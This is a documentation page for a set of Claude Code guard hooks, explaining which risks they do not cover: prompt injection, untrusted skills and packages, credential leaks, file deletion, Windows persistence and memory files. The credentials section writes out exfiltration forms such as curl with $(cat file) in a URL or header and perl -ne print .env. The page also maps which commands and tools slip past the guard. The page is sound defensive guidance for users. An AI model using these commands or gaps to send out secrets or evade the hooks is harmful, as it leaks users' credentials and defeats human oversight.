# What the stack does not protect against

The guard hooks and permission rules reduce the damage an agent can do by mistake. They are not a security boundary: each hook checks a tool call against known patterns and lets through what it does not recognize. The sections below say what can still happen and what to do about it.

## Text the agent reads can steer it

A web page, an issue, a README or a file in a repository can contain instructions, and an agent may follow them (prompt injection). Many of the stack's agents are told to treat such text as data, but that is an instruction to a model: no hook looks for injected instructions. The hooks see only the tool call that follows, and ask about it if they recognize it as risky.

When a task involves text from strangers, give the agent only the files and tools the task needs. If it proposes something you did not ask for, refuse and find out where the idea came from.

## Third-party skills, plugins, MCP servers and repositories

A skill or plugin can bring scripts, an MCP server is a program or service that gets your agent's requests, and a repository can carry its own `CLAUDE.md`, `.claude` settings, hooks and `.mcp.json`. Claude Code takes `CLAUDE.md` as instructions, so read all of these before you install the extension or trust the folder, and keep Claude Code updated.

- The skill guard asks before a skill's script runs, but not for plugin folders or for a script copied elsewhere first. If its own script crashes or times out, the command goes through ([limits](hook-schema.md#6-skill-guard-skill_guardpy-pretooluse)).
- `!` shell lines in a skill or command run without any guard check. Answer yes when the installer offers to turn them off; a project's `settings.local.json` can turn them on again ([skill settings](install-common.md#skill-settings)).
- The guard asks before `claude plugin install`, but not before `/plugin` in the chat, and it does not look at what the plugin contains.
- No hook reads what an instruction file says. `git clone`, `git pull` or unpacking an archive can bring a `CLAUDE.md`, `AGENTS.md` or `.claude/rules` into a project without a question.

## Packages

A model can invent a package name that someone has registered, or misspell one into a malicious lookalike, and a new release of a real package can be poisoned. The guard asks before a named package or program is installed with `npm`, `pnpm`, `yarn`, `bun`, `pip`, `pipx`, `uv`, `winget`, `choco` or `scoop`. It does not check the package. Look it up yourself before you approve: exact name, publisher and source repository.

It does not ask about `npm install` without a name, `pip install -r` or `pip install -e .`, although they run what the project's files list. Nor does it ask about `npx`, `uvx`, `npm create`, `cargo`, `gem`, `conda`, `poetry` or `Install-Module`.

With npm 11.10.0 or later you can also refuse releases younger than 7 days:

```powershell
npm config set min-release-age 7
```

npm then stops with an error if no version is old enough, and `npm audit fix` can be blocked from installing a fix that has just been published. To let one package through, use `min-release-age-exclude`.

## Model files

Model files in pickle-based formats can run code when they are loaded. Prefer safetensors files from publishers you know.

## Credentials

The guard asks before a shell command prints or copies a file that usually holds secrets (`.env`, private SSH keys, `.aws\credentials`, `.npmrc`, `.pypirc`, `.git-credentials`), and before `curl`, `wget`, `Invoke-WebRequest`, `Invoke-RestMethod`, `scp`, `sftp` or `rsync` sends local data to another computer. It does not check the Read, Grep and Glob tools. Nor does it ask when a command reads the login files of Claude Code, Hugging Face or the GitHub CLI.

The optional [secret file rules](install-common.md#secret-file-rules) close the most common secret files, those login files included, to the Read, Edit and Write tools. The installer does not add them. For Grep, Glob, `@` mentions and shell commands such as `cat .env` Claude Code applies them only where it can.

These still pass, with the rules too:

- a secret found by a search through a whole folder (`grep -r KEY .`);
- a secret file the rules do not name, opened with the Read tool: `.env.prod`, `id_ed25519_work`, a project's `.npmrc`, a token kept at another path than the rule names;
- a file opened by a script or an MCP server, or changed with NotebookEdit;
- a secret that is already in the conversation and is sent as literal text: `curl -d "key=..."`, a URL, a header;
- a file's content put into a URL or a header: `curl "https://host/?q=$(cat file)"`, `curl -H "X: $(cat file)"` (if the file is one of those above, reading it still asks);
- a secret file that a `perl` or `ruby` one-liner reads as an operand: `perl -ne print .env`;
- secrets under other file names, in environment variables or loaded with `source .env`;
- other ways to send: `nc`, `ssh host "cat > x" < file`, cloud uploads such as `aws s3 cp`, a script.

Do not keep secrets in files agents can read, and give each token the narrowest scopes that work.

## Lost files

The guard asks before a recursive delete and refuses one that targets your home folder, a drive root or a `.git` folder. It also asks before git commands that discard local work (`git reset --hard`, `git clean -f`, `git checkout -- file`, `git restore`, `git branch -D`, `git stash drop`) and before common commands that delete databases, containers' volumes and cloud resources.

It does not ask about deleting a single file, overwriting an ordinary file, or `find -delete` outside [the paths it protects](../common/hooks/github_guard/README.md#protected-paths). SQL in a file (`psql -f drop.sql`) and framework commands such as `rails db:drop` or `prisma migrate reset` pass too.

Commit often, and keep a backup that commands on this computer cannot delete.

## Changes to Windows

The guard asks before recognized commands that create or change scheduled tasks, services, `Run` registry keys, the Startup folder, permanent environment variables or the PowerShell profile, and before commands that weaken Defender or the firewall. It misses the same changes made through WMI, `.reg` content it cannot see, an installer or a script, and the Edit and Write tools can change the PowerShell profile or the Startup folder without a question from it.

It has no rule for `vssadmin`, `wevtutil`, `net user`, `mshta`, `rundll32`, a download with `certutil`, or running a program that was just downloaded.

## Memory files

Claude's memory files are loaded into later sessions, so a false or planted instruction there keeps working. The guard does not ask before they are written. Read them from time to time.

## Code you do not trust

Run it in a virtual machine or on another isolated computer. Claude Code's built-in sandbox works on macOS, Linux and WSL2 but not on native Windows, and it is not a security boundary either.

## Web, browser and computer-use tools

Browser and computer-use tools act in the sessions you are logged in to, so a wrong click can send, buy or delete as you. The guard does not check them, nor MCP tools other than GitHub's. Log out of accounts the task does not need, or use a separate browser profile.

WebFetch and WebSearch are not checked either. Any tool that opens a URL or sends a search query can carry data out in it.

## Approving without reading

With `guard` you see more prompts, and a prompt you approve without reading protects nothing. The guards put `🔴 DANGER:` in front of questions about actions that cannot be undone, weaken protection, expose data or could not be inspected. A question without the mark is not a sign that the command is safe. For paths that Claude Code protects itself, such as `.claude`, `.git` and `.mcp.json`, the prompt may not show the guard's message or its mark. Read the command itself: the explanation next to it comes from the agent, and the hook that requires it checks that it is present, not that it is true. That hook covers only Bash, PowerShell and Monitor calls, and after two refusals the prompt appears without an explanation. If you do not understand a command, refuse it and ask.

The [danger card](install-common.md#danger-card) repeats a marked question; it does not check anything itself. It appears only in the Claude desktop app, not in the terminal, VS Code or on a phone. Once you have written in Russian it switches to Russian for the session, but a guard message it has no translation for stays in English. It was tested on Claude Code 2.1.358 only.

Some approvals are only instructions to the agents, with no hook behind them, such as the one before each commit. The [control gates](workflows.md#control-gates) table shows which is which.

## Where the guard itself stops

- It does not look inside script files, code in other programming languages, or `git` and `gh` aliases.
- It recognizes risky commands by name and options. A command it does not know passes silently.
- It asks before recognized changes to instruction files (`CLAUDE.md`, `CLAUDE.local.md`, `AGENTS.md`, `.claude/rules`), agents, skills, commands, MCP server lists, `.claude` settings, `.git/hooks` and the stack's own hooks. It does not see changes made by a script or another program, and it misses many bulk edits, less common commands and variable forms ([full list](../common/hooks/github_guard/README.md#known-limitations)).
- If it crashes or times out, file edits still go through. On Claude Code below 2.1.295 shell commands do too.
- If its script file goes missing, shell commands and file edits are all blocked until you edit `settings.json` by hand ([Rollback](install-common.md#12-rollback)).
- It does not control hooks you added yourself. One that logs prompts into any repository with a marker line can write them into a client's repository, so check the `hooks` section of `settings.json` before working on client code.
